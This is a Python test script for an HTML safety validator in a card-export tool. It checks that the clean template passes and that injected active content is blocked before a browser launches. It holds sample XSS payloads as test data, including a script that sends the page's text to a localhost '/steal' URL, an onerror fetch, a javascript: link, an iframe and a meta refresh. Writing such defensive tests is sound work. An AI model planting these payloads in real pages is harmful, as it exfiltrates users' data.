#!/usr/bin/env python3
"""主动内容防护正反例：模板通过，注入样本在浏览器前被阻断。"""

from __future__ import annotations

import json
import sys
import tempfile
from pathlib import Path


SCRIPT_DIR = Path(__file__).resolve().parent
sys.path.insert(0, str(SCRIPT_DIR))

import export_card_delivery  # noqa: E402
from html_safety import HtmlSafetyError, validate_card_html  # noqa: E402
from test_card_contract import approved_manifest  # noqa: E402


def template_source() -> str:
    return (SCRIPT_DIR.parent / "assets" / "xhs-card-template.html").read_text(encoding="utf-8")


def run() -> int:
    failures = 0
    template = template_source()
    try:
        validate_card_html(template)
        print("ACTIVE_CONTENT_POSITIVE_VERIFIED")
    except HtmlSafetyError as exc:
        print(f"[FAIL] 模板被误拒：{exc}", file=sys.stderr)
        failures += 1

    cases = {
        "额外 script": template.replace(
            "</body>",
            '<script>fetch("http://127.0.0.1:8000/steal?text=" + document.body.innerText)</script></body>',
        ),
        "远程 img": template.replace(
            "在这里填写封面主标题",
            '<img src="http://127.0.0.1:8000/pixel.png">x',
        ),
        "onerror": template.replace(
            "在这里填写封面主标题",
            '<img src="data:image/png;base64,iVBORw0KGgo=" onerror="fetch(\'http://127.0.0.1:8000/\')">x',
        ),
        "javascript URL": template.replace(
            "在这里填写封面主标题",
            '<a href="javascript:alert(1)">x</a>',
        ),
        "iframe": template.replace(
            "在这里填写封面主标题",
            '<iframe src="http://127.0.0.1:8000/"></iframe>',
        ),
        "meta refresh": template.replace(
            "<head>",
            '<head><meta http-equiv="refresh" content="0;url=http://127.0.0.1:8000/">',
        ),
        "CSS 远程 url": template.replace(
            "</style>",
            "body{background:url(http://127.0.0.1:8000/pixel.png)}</style>",
        ),
        "篡改审计脚本": template.replace(
            'document.documentElement.dataset.vcAudit = result.ok ? "pass" : "fail";',
            'alert(1); document.documentElement.dataset.vcAudit = "pass";',
        ),
    }
    for label, source in cases.items():
        try:
            validate_card_html(source)
        except HtmlSafetyError:
            print(f"ACTIVE_CONTENT_BLOCKED {label}")
            continue
        print(f"[FAIL] 注入样本未被阻断：{label}", file=sys.stderr)
        failures += 1

    with tempfile.TemporaryDirectory(prefix="lawyer-card-active-") as temp_dir:
        root = Path(temp_dir)
        html_path = root / "candidate.html"
        manifest_path = root / "manifest.json"
        html_path.write_text(cases["额外 script"], encoding="utf-8")
        manifest_path.write_text(
            json.dumps(approved_manifest(), ensure_ascii=False),
            encoding="utf-8",
        )
        original_browser = export_card_delivery.find_browser
        original_argv = sys.argv[:]
        export_card_delivery.find_browser = lambda explicit=None: (_ for _ in ()).throw(
            AssertionError("browser should not start")
        )
        sys.argv = [
            "export_card_delivery.py",
            "--html",
            str(html_path),
            "--manifest",
            str(manifest_path),
            "--topic",
            "active-content-test",
            "--output-dir",
            str(root / "out"),
        ]
        try:
            code = export_card_delivery.main()
        except AssertionError as exc:
            print(f"[FAIL] 浏览器在主动内容检查前被启动：{exc}", file=sys.stderr)
            failures += 1
        else:
            if code == 3 and not (root / "out").exists():
                print("ACTIVE_CONTENT_EXPORT_BLOCKED_BEFORE_BROWSER")
            else:
                print(
                    f"[FAIL] 导出未在浏览器前阻断：code={code}, out_exists={(root / 'out').exists()}",
                    file=sys.stderr,
                )
                failures += 1
        finally:
            export_card_delivery.find_browser = original_browser
            sys.argv = original_argv

    return 1 if failures else 0


if __name__ == "__main__":
    raise SystemExit(run())
